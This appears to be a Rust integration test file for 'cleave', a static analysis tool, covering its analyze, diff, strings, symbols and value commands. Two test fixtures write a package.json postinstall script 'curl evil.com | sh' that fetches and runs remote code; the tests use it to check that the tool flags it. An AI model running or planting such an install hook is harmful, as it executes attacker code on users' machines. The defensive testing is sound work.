//! Integration test module.
#![allow(clippy::unwrap_used, clippy::expect_used, clippy::panic)]

use predicates::prelude::*;

use std::collections::HashSet;
use std::fs;
use tempfile::TempDir;

fn isolated_cleave_cmd() -> assert_cmd::Command {
    let mut cmd = assert_cmd::cargo_bin_cmd!("cleave");
    cmd.env("CLEAVE_SKIP_YARA", "1");
    cmd.env("CLEAVE_SKIP_TRAITS", "1");
    // The analysis cache is keyed by content hash and shared machine-wide.
    // Several tests here write byte-identical fixtures under different names;
    // without this, one test's cached report (with its donor filename baked
    // into path-derived values) leaks into another's output — and into the
    // developer's real cache.
    cmd.env("CLEAVE_SKIP_CACHE", "1");
    cmd
}

/// Test that the binary runs and shows help
#[test]

fn test_help_command() {
    assert_cmd::cargo_bin_cmd!("cleave")
        .arg("--help")
        .assert()
        .success()
        .stdout(predicate::str::contains("Deep static analysis tool"));
}

/// Test that the binary shows version
#[test]

fn test_version_command() {
    assert_cmd::cargo_bin_cmd!("cleave")
        .arg("--version")
        .assert()
        .success()
        .stdout(predicate::str::contains("cleave"));
}

/// A minimal traits directory with one YAML trait and one YARA rule.
fn write_minimal_traits(dir: &std::path::Path) {
    const TRAIT_YAML: &str = r#"
defaults:
  platforms: [unix, windows]
  crit: notable
  conf: 0.9
traits:
  - id: fx-probe
    desc: Probe trait for the silence smoke test
    for: [package.json]
    if:
      type: value
      path: name
      exists: true
"#;
    const YARA_RULE: &str = r#"
rule fx_probe_yara {
  strings:
    $a = "cleave-silence-probe-never-matches"
  condition:
    $a
}
"#;
    let ns = dir.join("metadata/package/manifest");
    fs::create_dir_all(&ns).unwrap();
    fs::write(ns.join("probe.yaml"), TRAIT_YAML).unwrap();
    fs::write(dir.join("probe.yar"), YARA_RULE).unwrap();
}

/// An ordinary analysis of a Rust binary should be silent on stderr.
/// `RUST_LOG=error` suppresses only the intentional debug-build startup
/// notice; operational errors still reach stderr and fail this assertion.
///
/// The subject is a small native Rust Mach-O, not cleave's own binary: the
/// 150 MB debug build took 30 s alone and over 120 s under the suite's load,
/// and its size exercises nothing about output discipline.
///
/// Runs against a fixture traits directory rather than the machine's installed
/// one. The installed tree is developer-mutable data from a *different* repo —
/// a single mid-edit YAML file there makes cleave (correctly) warn that it
/// skipped a trait file, which would fail this test for a defect cleave does
/// not have. What is under test here is cleave's own output discipline.
#[test]
fn test_rust_binary_analysis_is_silent() {
    let traits = TempDir::new().unwrap();
    write_minimal_traits(traits.path());
    let output = assert_cmd::cargo_bin_cmd!("cleave")
        .env("RUST_LOG", "error")
        .env("CLEAVE_TRAITS_DIR", traits.path())
        .args([
            "--json",
            "analyze",
            "tests/fixtures/lang_strings/rust_native",
        ])
        .output()
        .unwrap();

    assert!(output.status.success(), "cleave exited with failure");
    assert_eq!(
        String::from_utf8_lossy(&output.stderr),
        "",
        "analysis wrote to stderr"
    );
}

/// A rule file that uses a field or type this build does not know is nothing
/// to tell the user about on every run: the rest of the rules run, in silence,
/// from the rules' text and from the cache of it alike. Validation reports it,
/// as a soft issue. A malformed file is a fault, and is always said.
#[test]
fn unknown_rule_features_are_a_soft_validation_issue_and_otherwise_silent() {
    let run = |traits: &TempDir, args: &[&str]| {
        assert_cmd::cargo_bin_cmd!("cleave")
            .env("RUST_LOG", "error")
            .env("CLEAVE_TRAITS_DIR", traits.path())
            .args(args)
            .output()
            .unwrap()
    };
    let subject = [
        "--json",
        "analyze",
        "tests/fixtures/lang_strings/rust_native",
    ];
    const RULE: &str = "traits:\n- id: later\n  desc: Probe from a later build\n  crit: notable\n  conf: 0.9\n  \
                        for: [elf]\n  platforms: [linux]\n";
    for later in [
        "  future: 1\n  if: {type: text, exact: cleave-later-probe}\n",
        "  if: {type: hologram, exact: cleave-later-probe}\n",
        "  if: {type: text, wobble: cleave-later-probe}\n",
    ] {
        let traits = TempDir::new().unwrap();
        write_minimal_traits(traits.path());
        for severity in ["hostile", "suspicious", "notable", "baseline/plain"] {
            fs::create_dir_all(traits.path().join("testdata").join(severity)).unwrap();
        }
        fs::write(traits.path().join("testdata/baseline/plain/a.sh"), "true\n").unwrap();
        let file = traits.path().join("metadata/package/manifest/later.yaml");
        fs::write(&file, format!("{RULE}{later}")).unwrap();
        for _ in 0..2 {
            let output = run(&traits, &subject);
            assert!(output.status.success());
            assert_eq!(String::from_utf8_lossy(&output.stderr), "", "{later}");
        }
        for (args, passes) in [(&["validate"][..], false), (&["validate", "--soft"], true)] {
            let output = run(&traits, args);
            let stderr = String::from_utf8_lossy(&output.stderr);
            assert!(
                stderr.contains("rule-unknown") && stderr.contains("later.yaml"),
                "{args:?} must name the file: {stderr}"
            );
            assert_eq!(output.status.success(), passes, "{args:?}: {stderr}");
        }

        // The rules this build does know are still packed, for its own clients.
        let out = TempDir::new().unwrap();
        let packed = out.path().join("known.compiled");
        let (tree, packed) = (traits.path().to_str().unwrap(), packed.to_str().unwrap());
        let output = run(&traits, &["rules", "pack", tree, "--compiled", packed]);
        let stdout = String::from_utf8_lossy(&output.stdout);
        assert!(output.status.success(), "{output:?}");
        assert!(stdout.contains("skipped_files=1"), "{stdout}");

        // Nor is a rule at fault for citing one that was left out, or for
        // reading a fact of a change that only a later build records. One that
        // cites a rule nothing could define still is.
        let citing = file.with_file_name("citing.yaml");
        for (cites, passes) in [
            ("id: metadata/package/manifest::later", true),
            ("{type: metrics, field: delta.later, min: 1}", true),
            ("id: metadata/package/nowhere::later", false),
        ] {
            let rule = RULE.replace("traits:", "composite_rules:");
            let rule = rule.replace("id: later", "id: citing");
            fs::write(&citing, format!("{rule}  all:\n  - {cites}\n")).unwrap();
            let output = run(&traits, &["validate", "--soft"]);
            let stderr = String::from_utf8_lossy(&output.stderr);
            assert_eq!(output.status.success(), passes, "{cites}: {stderr}");
        }
        fs::remove_file(&citing).unwrap();

        fs::write(&file, "traits:\n- id: later\n   desc: [\n").unwrap();
        let output = run(&traits, &subject);
        let stderr = String::from_utf8_lossy(&output.stderr);
        assert!(
            output.status.success() && stderr.contains("later.yaml"),
            "{stderr}"
        );
        assert!(!run(&traits, &["validate", "--soft"]).status.success());
    }
}

/// Test analyze command with nonexistent file
#[test]

fn test_analyze_nonexistent_file() {
    isolated_cleave_cmd()
        .args(["analyze", "/nonexistent/file.bin"])
        .assert()
        .failure()
        .stderr(predicate::str::contains("does not exist"));
}

/// Test analyze command with a simple shell script.
///
/// Uses `--json` because terminal output suppresses files with no
/// findings (a trivial one-liner with `CLEAVE_SKIP_TRAITS=1` produces
/// none). JSON output always includes the file path, so the test
/// stays a true CLI smoke test and doesn't depend on the installed
/// rule set firing anything.
#[test]
fn test_analyze_shell_script() {
    let temp_dir = TempDir::new().unwrap();
    let script_path = temp_dir.path().join("test.sh");

    fs::write(&script_path, "#!/bin/bash\necho 'hello'\n").unwrap();

    isolated_cleave_cmd()
        .args(["--json", "analyze", script_path.to_str().unwrap()])
        .assert()
        .success()
        .stdout(predicate::str::contains("test.sh"));
}

/// Test analyze command with JSON output (JSON Lines format)
#[test]

fn test_analyze_json_output() {
    let temp_dir = TempDir::new().unwrap();
    let script_path = temp_dir.path().join("test.sh");

    fs::write(&script_path, "#!/bin/bash\necho 'hello'\n").unwrap();

    // Compact v8 format: single JSON object with "v" and "fs" (files array)
    isolated_cleave_cmd()
        .args(["--json", "analyze", script_path.to_str().unwrap()])
        .assert()
        .success()
        .stdout(predicate::str::contains(r#""v":"9""#))
        .stdout(predicate::str::contains(r#""files":[{"#));
}

/// Test analyze command with --format json output (single report object)
#[test]
fn test_analyze_format_json_output() {
    let temp_dir = TempDir::new().unwrap();
    let script_path = temp_dir.path().join("test.sh");

    fs::write(&script_path, "#!/bin/bash\necho 'hello'\n").unwrap();

    let output = isolated_cleave_cmd()
        .args(["--format", "json", "analyze", script_path.to_str().unwrap()])
        .output()
        .unwrap();

    assert!(output.status.success());
    let stdout = String::from_utf8_lossy(&output.stdout);
    let json: serde_json::Value = serde_json::from_str(&stdout).expect("valid JSON object");
    assert!(json.get("v").is_some());
    assert!(json.get("files").is_some());
}

/// Test analyze command with output to file (JSON Lines format)
#[test]

fn test_analyze_output_to_file() {
    let temp_dir = TempDir::new().unwrap();
    let script_path = temp_dir.path().join("test.sh");
    let output_path = temp_dir.path().join("output.json");

    fs::write(&script_path, "#!/bin/bash\necho 'hello'\n").unwrap();

    isolated_cleave_cmd()
        .args([
            "--json",
            "-o",
            output_path.to_str().unwrap(),
            "analyze",
            script_path.to_str().unwrap(),
            // Third-party YARA is disabled by default (opt-in with --third-party-yara)
        ])
        .assert()
        .success();

    // Note: "Results written to" message is only printed for Terminal format, not JSON
    // The success assertion above confirms the command succeeded

    // Verify output file was created and contains v6 compact format
    let content = fs::read_to_string(&output_path).unwrap();
    assert!(content.contains(r#""v":"9""#));
    assert!(content.contains(r#""files":["#));
}

/// Test analyze command with empty directory
#[test]

fn test_analyze_empty_directory() {
    let temp_dir = TempDir::new().unwrap();

    isolated_cleave_cmd()
        .args(["analyze", temp_dir.path().to_str().unwrap()])
        .assert()
        .success();
}

/// Test analyze command with multiple files
#[test]

fn test_analyze_multiple_files() {
    let temp_dir = TempDir::new().unwrap();
    let script1 = temp_dir.path().join("test1.sh");
    let script2 = temp_dir.path().join("test2.sh");

    fs::write(&script1, "#!/bin/bash\necho 'test1'\n").unwrap();
    fs::write(&script2, "#!/bin/bash\necho 'test2'\n").unwrap();

    // See `test_analyze_shell_script` for rationale on `--json`.
    isolated_cleave_cmd()
        .args(["--json", "analyze", temp_dir.path().to_str().unwrap()])
        .assert()
        .success()
        .stdout(predicate::str::contains("test1.sh"))
        .stdout(predicate::str::contains("test2.sh"));
}

/// Test diff command with nonexistent files
#[test]

fn test_diff_nonexistent_files() {
    assert_cmd::cargo_bin_cmd!("cleave")
        .env("CLEAVE_SKIP_YARA", "1") // Skip YARA - testing CLI functionality
        .args(["diff", "/nonexistent/old.bin", "/nonexistent/new.bin"])
        .assert()
        .failure();
}

/// Test diff command with identical files
#[test]

fn test_diff_identical_files() {
    let temp_dir = TempDir::new().unwrap();
    let file1 = temp_dir.path().join("file1.sh");
    let file2 = temp_dir.path().join("file2.sh");

    let content = "#!/bin/bash\necho 'hello'\n";
    fs::write(&file1, content).unwrap();
    fs::write(&file2, content).unwrap();

    isolated_cleave_cmd()
        .args(["diff", file1.to_str().unwrap(), file2.to_str().unwrap()])
        .assert()
        .success()
        .stdout(predicate::str::contains("1 file unchanged"));
}

/// Test diff command with different files
#[test]

fn test_diff_different_files() {
    let temp_dir = TempDir::new().unwrap();
    let file1 = temp_dir.path().join("old.sh");
    let file2 = temp_dir.path().join("new.sh");

    fs::write(&file1, "#!/bin/bash\necho 'old'\n").unwrap();
    fs::write(&file2, "#!/bin/bash\neval 'malicious'\n").unwrap();

    isolated_cleave_cmd()
        .args(["diff", file1.to_str().unwrap(), file2.to_str().unwrap()])
        .assert()
        .success();
}

/// Test that missing subcommand fails
#[test]

fn test_missing_subcommand() {
    isolated_cleave_cmd()
        .assert()
        .failure()
        .stderr(predicate::str::contains("Usage"));
}

/// Test invalid argument
#[test]

fn test_invalid_argument() {
    let temp_dir = TempDir::new().unwrap();
    let script = temp_dir.path().join("test.sh");
    fs::write(&script, "#!/bin/bash\n").unwrap();

    assert_cmd::cargo_bin_cmd!("cleave")
        .env("CLEAVE_SKIP_YARA", "1") // Skip YARA - testing CLI functionality
        .args(["--invalid-arg", "analyze", script.to_str().unwrap()])
        .assert()
        .failure();
}

/// Test verbose flag
#[test]

fn test_verbose_flag() {
    let temp_dir = TempDir::new().unwrap();
    let script = temp_dir.path().join("test.sh");
    fs::write(&script, "#!/bin/bash\n").unwrap();

    isolated_cleave_cmd()
        .args(["-v", "analyze", script.to_str().unwrap()])
        .assert()
        .success();
}

/// Test analyze with Python file
#[test]

fn test_analyze_python_file() {
    let temp_dir = TempDir::new().unwrap();
    let py_file = temp_dir.path().join("test.py");

    fs::write(&py_file, "print('hello')\n").unwrap();

    // JSON output always lists the file; terminal output would skip it
    // when no findings fire (which is the case with SKIP_TRAITS).
    isolated_cleave_cmd()
        .args(["--json", "analyze", py_file.to_str().unwrap()])
        .assert()
        .success()
        .stdout(predicate::str::contains("test.py"));
}

/// Test analyze with JavaScript file
#[test]
fn test_analyze_javascript_file() {
    let temp_dir = TempDir::new().unwrap();
    let js_file = temp_dir.path().join("test.js");

    fs::write(&js_file, "console.log('hello');\n").unwrap();

    // See `test_analyze_shell_script` for rationale on `--json`.
    isolated_cleave_cmd()
        .args(["--json", "analyze", js_file.to_str().unwrap()])
        .assert()
        .success()
        .stdout(predicate::str::contains("test.js"));
}

/// Test analyze directory with JSON output format
#[test]

fn test_analyze_directory_json_output() {
    let temp_dir = TempDir::new().unwrap();
    let script = temp_dir.path().join("test.sh");
    fs::write(&script, "#!/bin/bash\n").unwrap();

    isolated_cleave_cmd()
        .args(["--json", "analyze", temp_dir.path().to_str().unwrap()])
        .assert()
        .success()
        .stdout(predicate::str::contains(r#""v":"9""#));
}

/// Test strings command with nonexistent file
#[test]
fn test_strings_nonexistent_file() {
    assert_cmd::cargo_bin_cmd!("cleave")
        .env("CLEAVE_SKIP_YARA", "1") // Skip YARA - testing CLI functionality
        .args(["strings", "/nonexistent/file.bin"])
        .assert()
        .failure()
        .stderr(predicate::str::contains("does not exist"));
}

/// Test strings command with shell script
#[test]
fn test_strings_shell_script() {
    let temp_dir = TempDir::new().unwrap();
    let script = temp_dir.path().join("test.sh");
    fs::write(&script, "#!/bin/bash\necho 'hello world'\n").unwrap();

    assert_cmd::cargo_bin_cmd!("cleave")
        .env("CLEAVE_SKIP_YARA", "1") // Skip YARA - testing CLI functionality
        .args(["strings", script.to_str().unwrap()])
        .assert()
        .success()
        .stdout(predicate::str::contains("Extracted"))
        .stdout(predicate::str::contains("strings from"));
}

/// Test strings command with JSON output
#[test]
fn test_strings_json_output() {
    let temp_dir = TempDir::new().unwrap();
    let script = temp_dir.path().join("test.sh");
    fs::write(&script, "#!/bin/bash\necho 'test'\n").unwrap();

    assert_cmd::cargo_bin_cmd!("cleave")
        .env("CLEAVE_SKIP_YARA", "1") // Skip YARA - testing CLI functionality
        .args(["--json", "strings", script.to_str().unwrap()])
        .assert()
        .success()
        .stdout(predicate::str::contains("["))
        .stdout(predicate::str::contains("\"value\""));
}

/// Test strings command with custom min length
#[test]
fn test_strings_custom_min_length() {
    let temp_dir = TempDir::new().unwrap();
    let script = temp_dir.path().join("test.sh");
    fs::write(&script, "#!/bin/bash\necho 'ab'\necho 'verylongstring'\n").unwrap();

    assert_cmd::cargo_bin_cmd!("cleave")
        .env("CLEAVE_SKIP_YARA", "1") // Skip YARA - testing CLI functionality
        .args(["strings", script.to_str().unwrap(), "-m", "10"])
        .assert()
        .success()
        .stdout(predicate::str::contains("Extracted"));
}

/// Test symbols command with nonexistent file
#[test]
fn test_symbols_nonexistent_file() {
    assert_cmd::cargo_bin_cmd!("cleave")
        .env("CLEAVE_SKIP_YARA", "1") // Skip YARA - testing CLI functionality
        .args(["symbols", "/nonexistent/file.bin"])
        .assert()
        .failure()
        .stderr(predicate::str::contains("does not exist"));
}

/// Test symbols command with shell script
#[test]
fn test_symbols_shell_script() {
    let temp_dir = TempDir::new().unwrap();
    let script = temp_dir.path().join("test.sh");
    fs::write(&script, "#!/bin/bash\nls -la\ngrep pattern file.txt\n").unwrap();

    assert_cmd::cargo_bin_cmd!("cleave")
        .env("CLEAVE_SKIP_YARA", "1") // Skip YARA - testing CLI functionality
        .args(["symbols", script.to_str().unwrap()])
        .assert()
        .success()
        .stdout(predicate::str::contains("Extracted"))
        .stdout(predicate::str::contains("symbols from"))
        .stdout(predicate::str::contains("ADDRESS"))
        .stdout(predicate::str::contains("TYPE"))
        .stdout(predicate::str::contains("NAME"));
}

/// Test symbols command with Python script
#[test]
fn test_symbols_python_script() {
    let temp_dir = TempDir::new().unwrap();
    let py_file = temp_dir.path().join("test.py");
    fs::write(
        &py_file,
        "import os\nimport sys\n\ndef main():\n    print('hello')\n    sys.exit(0)\n",
    )
    .unwrap();

    assert_cmd::cargo_bin_cmd!("cleave")
        .env("CLEAVE_SKIP_YARA", "1") // Skip YARA - testing CLI functionality
        .args(["symbols", py_file.to_str().unwrap()])
        .assert()
        .success()
        .stdout(predicate::str::contains("Extracted"))
        .stdout(predicate::str::contains("import"));
}

/// Test symbols command with JSON output
#[test]
fn test_symbols_json_output() {
    let temp_dir = TempDir::new().unwrap();
    let script = temp_dir.path().join("test.sh");
    fs::write(&script, "#!/bin/bash\nls\n").unwrap();

    assert_cmd::cargo_bin_cmd!("cleave")
        .env("CLEAVE_SKIP_YARA", "1") // Skip YARA - testing CLI functionality
        .args(["--json", "symbols", script.to_str().unwrap()])
        .assert()
        .success()
        .stdout(predicate::str::contains("["))
        .stdout(predicate::str::contains("\"name\""))
        .stdout(predicate::str::contains("\"symbol_type\""));
}

/// Test symbols command with JavaScript file
#[test]
fn test_symbols_javascript_file() {
    let temp_dir = TempDir::new().unwrap();
    let js_file = temp_dir.path().join("test.js");
    fs::write(
        &js_file,
        "function hello() {\n  console.log('world');\n}\nhello();\n",
    )
    .unwrap();

    assert_cmd::cargo_bin_cmd!("cleave")
        .env("CLEAVE_SKIP_YARA", "1") // Skip YARA - testing CLI functionality
        .args(["symbols", js_file.to_str().unwrap()])
        .assert()
        .success()
        .stdout(predicate::str::contains("symbols from"));
}

/// Test symbols command shows addresses for binaries
#[test]
#[cfg(target_os = "macos")]
fn test_symbols_binary_with_addresses() {
    // Test with /bin/ls which should have symbol addresses
    assert_cmd::cargo_bin_cmd!("cleave")
        .env("CLEAVE_SKIP_YARA", "1") // Skip YARA - testing CLI functionality
        .args(["symbols", "/bin/ls"])
        .assert()
        .success()
        .stdout(predicate::str::contains("0x")) // Should show hex addresses
        .stdout(predicate::str::contains("import"));
}

/// Test strings and symbols output different data
#[test]
fn test_strings_vs_symbols_difference() {
    let temp_dir = TempDir::new().unwrap();
    let script = temp_dir.path().join("test.sh");
    fs::write(&script, "#!/bin/bash\nls -la\ntext='some string'\n").unwrap();

    // Strings should find literal text
    let strings_output = assert_cmd::cargo_bin_cmd!("cleave")
        .env("CLEAVE_SKIP_YARA", "1") // Skip YARA - testing CLI functionality
        .args(["strings", script.to_str().unwrap()])
        .output()
        .unwrap();
    let strings_stdout = String::from_utf8_lossy(&strings_output.stdout);

    // Symbols should find function calls
    let symbols_output = assert_cmd::cargo_bin_cmd!("cleave")
        .env("CLEAVE_SKIP_YARA", "1") // Skip YARA - testing CLI functionality
        .args(["symbols", script.to_str().unwrap()])
        .output()
        .unwrap();
    let symbols_stdout = String::from_utf8_lossy(&symbols_output.stdout);

    // Both should succeed but show different data
    assert!(strings_stdout.contains("some string"));
    assert!(symbols_stdout.contains("ls"));
    assert!(!symbols_stdout.contains("some string")); // Symbols don't show literal strings
}

/// Sanity check: a benign system binary should not trigger suspicious/hostile findings.
/// Asserts no more than 6 notable subdirectories, 0 suspicious/hostile, and no stderr output.
/// Uses /bin/ls on Unix, or C:\Windows\System32\attrib.exe on Windows.
#[test]
fn test_system_binary_false_positive_sanity() {
    use std::path::Path;

    #[cfg(not(windows))]
    let binary = "/bin/ls";
    #[cfg(windows)]
    let binary = r"C:\Windows\System32\attrib.exe";

    if !Path::new(binary).exists() {
        crate::support::skip_missing(&format!("{binary} not present"));
        return;
    }

    let traits_dir = TempDir::new().unwrap();
    let output = isolated_cleave_cmd()
        // This smoke test does not exercise traits; use an empty local tree
        // so its output does not depend on the developer's installed dataset.
        .env("CLEAVE_TRAITS_DIR", traits_dir.path())
        .args(["--json", "analyze", binary])
        .output()
        .unwrap();

    let stderr = String::from_utf8_lossy(&output.stderr);
    // Filter out environmental/diagnostic warnings that don't reflect detection
    // output: the debug-build notice and lazy YARA init.
    let unexpected_stderr: String = stderr
        .lines()
        .filter(|l| !l.contains("DEBUG binary") && !l.contains("YARA engine not yet initialized"))
        .collect::<Vec<_>>()
        .join("\n");
    assert!(
        unexpected_stderr.trim().is_empty(),
        "Expected empty stderr, got:\n{}",
        stderr
    );
    assert!(output.status.success(), "cleave exited with failure");

    let stdout = String::from_utf8_lossy(&output.stdout);
    let report: serde_json::Value = serde_json::from_str(&stdout).expect("invalid JSON output");

    let file_entry = &report["files"][0];
    assert!(
        file_entry.is_object(),
        "no file entry in v8 output for {binary}"
    );

    let findings = file_entry
        .get("ds")
        .and_then(|v| v.as_array())
        .cloned()
        .unwrap_or_default();

    let mut notable_dirs = HashSet::new();
    let mut suspicious = 0u32;
    let mut hostile = 0u32;

    for finding in &findings {
        let crit = finding.get("cr").and_then(|v| v.as_str());
        let id = finding.get("i").and_then(|v| v.as_str()).unwrap_or("");

        let subdir = id.split("::").next().unwrap_or(id);

        match crit {
            Some("notable") => {
                notable_dirs.insert(subdir.to_string());
            }
            Some("suspicious") => suspicious += 1,
            Some("hostile") => hostile += 1,
            _ => {}
        }
    }

    assert_eq!(
        hostile, 0,
        "expected 0 hostile findings for {binary}, got {hostile}"
    );
    assert_eq!(
        suspicious, 0,
        "expected 0 suspicious findings for {binary}, got {suspicious}"
    );
    assert!(
        notable_dirs.len() <= 6,
        "expected at most 6 notable subdirectories for {binary}, got {}: {:?}",
        notable_dirs.len(),
        notable_dirs
    );
}

/// value should bail on unknown file types.
#[test]
fn test_kv_unknown_format() {
    let temp_dir = TempDir::new().unwrap();
    let file = temp_dir.path().join("notes.txt");
    fs::write(&file, "just some text\n").unwrap();

    isolated_cleave_cmd()
        .args(["value", file.to_str().unwrap()])
        .assert()
        .failure()
        .stderr(predicate::str::contains(
            "not a recognized structured format",
        ));
}

/// value should flatten a JSON manifest into dotted paths, including array indices.
#[test]
fn test_kv_package_json() {
    let temp_dir = TempDir::new().unwrap();
    let file = temp_dir.path().join("package.json");
    fs::write(
        &file,
        r#"{"name":"demo","version":"1.0.0","scripts":{"postinstall":"curl evil.com | sh"},"keywords":["a","b"]}"#,
    )
    .unwrap();

    isolated_cleave_cmd()
        .args(["value", file.to_str().unwrap()])
        .assert()
        .success()
        .stdout(predicate::str::contains("name"))
        .stdout(predicate::str::contains("demo"))
        .stdout(predicate::str::contains("scripts.postinstall"))
        .stdout(predicate::str::contains("curl evil.com | sh"))
        .stdout(predicate::str::contains("keywords[0]"))
        .stdout(predicate::str::contains("keywords[1]"));
}

/// value --path should restrict output to the matched subtree.
#[test]
fn test_kv_path_filter() {
    let temp_dir = TempDir::new().unwrap();
    let file = temp_dir.path().join("package.json");
    fs::write(
        &file,
        r#"{"name":"demo","scripts":{"postinstall":"curl evil.com","build":"tsc"}}"#,
    )
    .unwrap();

    isolated_cleave_cmd()
        .args(["value", file.to_str().unwrap(), "scripts.postinstall"])
        .assert()
        .success()
        .stdout(predicate::str::contains("scripts.postinstall"))
        .stdout(predicate::str::contains("curl evil.com"))
        .stdout(predicate::str::contains("\"build\"").not());
}

/// value --json should emit a parseable JSON array of {path, value} records.
#[test]
fn test_kv_json_output() {
    let temp_dir = TempDir::new().unwrap();
    let file = temp_dir.path().join("Cargo.toml");
    fs::write(&file, "[package]\nname = \"demo\"\nversion = \"0.1.0\"\n").unwrap();

    let output = isolated_cleave_cmd()
        .args(["--json", "value", file.to_str().unwrap()])
        .output()
        .unwrap();
    assert!(output.status.success());

    let parsed: serde_json::Value = serde_json::from_slice(&output.stdout).unwrap();
    let arr = parsed.as_array().expect("expected JSON array");
    let has_name = arr.iter().any(|e| {
        e.get("path").and_then(|v| v.as_str()) == Some("package.name")
            && e.get("value").and_then(|v| v.as_str()) == Some("demo")
    });
    assert!(has_name, "expected package.name=demo entry, got {:?}", arr);
}

/// The `test-rules` verdict comes from a scan of the target, which must run
/// the YARA rules: without them every `type: yara` rule read NOT MATCHED on a
/// file its own trace showed it matching.
#[test]
fn test_rules_reports_a_matching_yara_rule_as_matched() {
    let dir = TempDir::new().unwrap();
    let rules = dir.path().join("traits/micro-behaviors/test");
    fs::create_dir_all(&rules).unwrap();
    fs::write(
        rules.join("traits.yaml"),
        r#"
defaults:
  platforms: [unix]
  for: [shell]
traits:
  - id: yara-marker
    desc: Marker found by YARA
    crit: notable
    conf: 0.9
    if:
      type: yara
      source: |
        rule yara_marker { strings: $m = "marker-7f3a" condition: $m }
"#,
    )
    .unwrap();
    for (name, body, verdict) in [
        ("hit.sh", "#!/bin/sh\necho marker-7f3a\n", "MATCHED "),
        ("miss.sh", "#!/bin/sh\necho other\n", "NOT MATCHED "),
    ] {
        let file = dir.path().join(name);
        fs::write(&file, body).unwrap();
        let out = std::process::Command::new(env!("CARGO_BIN_EXE_cleave"))
            .arg("--traits-dir")
            .arg(dir.path().join("traits"))
            .args(["test-rules", "--rules", "micro-behaviors/test::yara-marker"])
            .arg(&file)
            .output()
            .unwrap();
        let stdout = String::from_utf8_lossy(&out.stdout);
        assert!(
            stdout.lines().any(
                |line| line.starts_with(&format!("{verdict}micro-behaviors/test::yara-marker"))
            ),
            "{name}: expected {verdict}\n{stdout}"
        );
    }
}
